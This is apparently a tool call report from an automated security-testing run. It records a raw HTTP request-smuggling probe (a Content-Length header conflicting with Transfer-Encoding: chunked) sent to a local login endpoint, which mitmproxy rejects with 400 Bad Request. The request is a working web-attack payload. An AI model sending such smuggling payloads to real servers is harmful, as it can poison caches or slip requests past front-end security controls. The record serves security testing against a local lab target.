# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2
- **Identifier**: hrs_cl_te_32852_login
- **Call ID**: 3KqjzBSsMzoA8h7vqNnCiAORwFs

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
packet: |-
    POST /login HTTP/1.1
    Host: 127.0.0.1:32852
    Content-Type: application/x-www-form-urlencoded
    Content-Length: 13
    Transfer-Encoding: chunked

    0

    SMUGGLED
redirect-times: 0
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:32852/login (https=false)
[info] request packet (155 bytes):
POST /login HTTP/1.1
Host: 127.0.0.1:32852
Content-Type: application/x-www-form-urlencoded
Content-Length: 11
Transfer-Encoding: chunked

0

SMUGGLED
[info] remote 127.0.0.1:32852 is open
[info] dns: 92ns, connect: 416.342µs, server: 8.801701ms, total: 11.897996ms
[info] response: HTTP/1.1 400 Bad Request (body size: 259)
[info] request packet [size:155] saved to /home/djx/yakit-projects/temp/http-request-3410128497.txt
[info] response packet [size:377] saved to /home/djx/yakit-projects/temp/http-response-1600659087.txt
[info] response packet (377 bytes):
HTTP/1.1 400 Bad Request
Server: mitmproxy 6.0.2
Connection: close
Content-Type: text/html
Content-Length: 259

<html>
            <head>
                <title>400 Bad Request</title>
            </head>
            <body>
            <h1>400 Bad Request</h1>
            <p>HttpSyntaxException(&#x27;Malformed chunked body&#x27;)</p>
            </body>
        </html>
``````````

## STDERR

(empty)
